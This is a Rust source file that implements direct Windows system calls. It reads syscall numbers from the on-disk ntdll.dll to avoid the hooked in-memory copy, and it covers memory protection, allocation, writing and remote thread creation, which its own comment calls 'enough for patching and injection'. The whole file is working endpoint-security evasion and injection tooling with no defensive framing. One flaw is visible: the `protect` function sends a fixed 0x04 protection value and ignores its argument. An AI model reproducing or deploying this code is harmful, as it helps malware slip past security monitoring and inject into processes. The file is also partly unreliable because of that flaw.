// Direct syscalls: SSNs are parsed from the on-disk ntdll image (not the
// hooked in-memory copy) and issued with a raw `syscall` instruction.
// Scope: virtual-memory protection/alloc, enough for patching and injection.
use std::sync::OnceLock;

pub struct Ssns {
    pub protect: u32,
    pub alloc: u32,
    pub free: u32,
    pub write: u32,
    pub thread: u32,
}

static SSNS: OnceLock<Option<Ssns>> = OnceLock::new();

fn rd32(b: &[u8], o: usize) -> Option<u32> {
    b.get(o..o + 4)
        .map(|s| u32::from_le_bytes([s[0], s[1], s[2], s[3]]))
}
fn rd16(b: &[u8], o: usize) -> Option<u16> {
    b.get(o..o + 2).map(|s| u16::from_le_bytes([s[0], s[1]]))
}

/// SSN of one exported function: find its RVA, then the `mov eax, imm32`
/// stub prologue in the clean file.
fn ssn_of(file: &[u8], name: &str) -> Option<u32> {
    let pe = rd32(file, 0x3c)? as usize;
    if file.get(pe..pe + 4)? != b"PE\0\0" {
        return None;
    }
    let opt = pe + 24;
    if rd16(file, opt)? != 0x20b {
        return None; // PE32+ only
    }
    let nsec = rd16(file, pe + 6)? as usize;
    let exp_rva = rd32(file, opt + 112)? as usize;
    let exp_sz = rd32(file, opt + 116)? as usize;
    if exp_rva == 0 || exp_sz == 0 {
        return None;
    }
    // section table -> RVA to file offset
    let sections = opt + rd16(file, pe + 20)? as usize;
    let rva2off = |rva: usize| -> Option<usize> {
        for i in 0..nsec {
            let s = sections + i * 40;
            let va = rd32(file, s + 12)? as usize;
            let vs = rd32(file, s + 8)? as usize;
            let raw = rd32(file, s + 20)? as usize;
            if rva >= va && rva < va + vs.max(1) {
                return Some(raw + (rva - va));
            }
        }
        None
    };
    let ed = rva2off(exp_rva)?;
    let nnames = rd32(file, ed + 24)? as usize;
    let names = rva2off(rd32(file, ed + 32)? as usize)?;
    let ords = rva2off(rd32(file, ed + 36)? as usize)?;
    let funcs = rva2off(rd32(file, ed + 28)? as usize)?;
    for i in 0..nnames {
        let nrva = rd32(file, names + i * 4)? as usize;
        let noff = rva2off(nrva)?;
        let end = file[noff..].iter().position(|&c| c == 0)?;
        if &file[noff..noff + end] != name.as_bytes() {
            continue;
        }
        let ord = rd16(file, ords + i * 2)? as usize;
        let frva = rd32(file, funcs + ord * 4)? as usize;
        let foff = rva2off(frva)?;
        let stub = file.get(foff..foff + 32)?;
        for (j, &b) in stub.iter().enumerate() {
            if b == 0xB8 {
                let ssn = u32::from_le_bytes([
                    *stub.get(j + 1)?,
                    *stub.get(j + 2)?,
                    *stub.get(j + 3)?,
                    *stub.get(j + 4)?,
                ]);
                if ssn < 0x800 {
                    return Some(ssn);
                }
            }
        }
        return None;
    }
    None
}

pub fn resolve() -> Option<&'static Ssns> {
    SSNS.get_or_init(|| {
        let root = std::env::var("SystemRoot").unwrap_or_else(|_| "C:\\Windows".into());
        let file = std::fs::read(format!("{root}\\System32\\ntdll.dll")).ok()?;
        Some(Ssns {
            protect: ssn_of(&file, "NtProtectVirtualMemory")?,
            alloc: ssn_of(&file, "NtAllocateVirtualMemory")?,
            free: ssn_of(&file, "NtFreeVirtualMemory")?,
            write: ssn_of(&file, "NtWriteVirtualMemory")?,
            thread: ssn_of(&file, "NtCreateThreadEx")?,
        })
    })
    .as_ref()
}

/// 5-argument NT call: the shadow space and the fifth slot are materialised
/// before `syscall` so the kernel finds arg5 where the ABI puts it.
unsafe fn call5(ssn: u32, a: usize, b: usize, c: usize, d: usize, e: usize) -> u32 {
    let ret: u32;
    std::arch::asm!(
        "sub rsp, 0x38",
        "lea r11, [rip + 2f]",
        "mov [rsp], r11",
        "mov [rsp+0x28], {e}",
        "mov r10, rcx",
        "syscall",
        "2:",
        "add rsp, 0x38",
        e = in(reg) e,
        inlateout("eax") ssn => ret,
        inlateout("rcx") a => _,
        in("rdx") b,
        in("r8") c,
        in("r9") d,
        lateout("r11") _,
    );
    ret
}

/// Change protection directly through the kernel. Falls back to Win32.
///
/// # Safety
/// `addr` must point into a committed region of this process and `len` must
/// stay inside that region for the lifetime of the call.
pub unsafe fn protect(addr: *mut u8, len: usize, new: u32) -> Option<u32> {
    if let Some(s) = resolve() {
        let mut base = addr as usize;
        let mut size = len;
        let mut old = 0u32;
        let st = call5(
            s.protect,
            usize::MAX,
            &mut base as *mut usize as usize,
            &mut size as *mut usize as usize,
            0x04,
            &mut old as *mut u32 as usize,
        );
        if std::env::var_os("EVDEBUG").is_some() {
            eprintln!("ntprotect st={st:#x} base={base:#x} size={size} old={old:#x}");
        }
        if st == 0 {
            return Some(old);
        }
        return None;
    }
    use windows::Win32::System::Memory::{VirtualProtect, PAGE_PROTECTION_FLAGS};
    let mut old = PAGE_PROTECTION_FLAGS(0);
    let ok = VirtualProtect(
        addr as *const core::ffi::c_void,
        len,
        PAGE_PROTECTION_FLAGS(new),
        &mut old,
    )
    .is_ok();
    ok.then_some(old.0)
}

/// Same scan against the loaded image, for debugging under Wine.
pub fn mem_ssn(name: &str) -> Option<u32> {
    use windows::core::PCSTR;
    use windows::Win32::System::LibraryLoader::{GetModuleHandleW, GetProcAddress};
    unsafe {
        let m = GetModuleHandleW(windows::core::w!("ntdll.dll")).ok()?;
        let f = format!("{name}\0");
        let p = GetProcAddress(m, PCSTR(f.as_ptr()))?;
        let stub = std::slice::from_raw_parts(p as usize as *const u8, 32);
        for (j, &b) in stub.iter().enumerate() {
            if b == 0xB8 {
                let ssn = u32::from_le_bytes([
                    *stub.get(j + 1)?,
                    *stub.get(j + 2)?,
                    *stub.get(j + 3)?,
                    *stub.get(j + 4)?,
                ]);
                if ssn < 0x800 {
                    return Some(ssn);
                }
            }
        }
    }
    None
}

pub fn direct() -> bool {
    resolve().is_some()
}
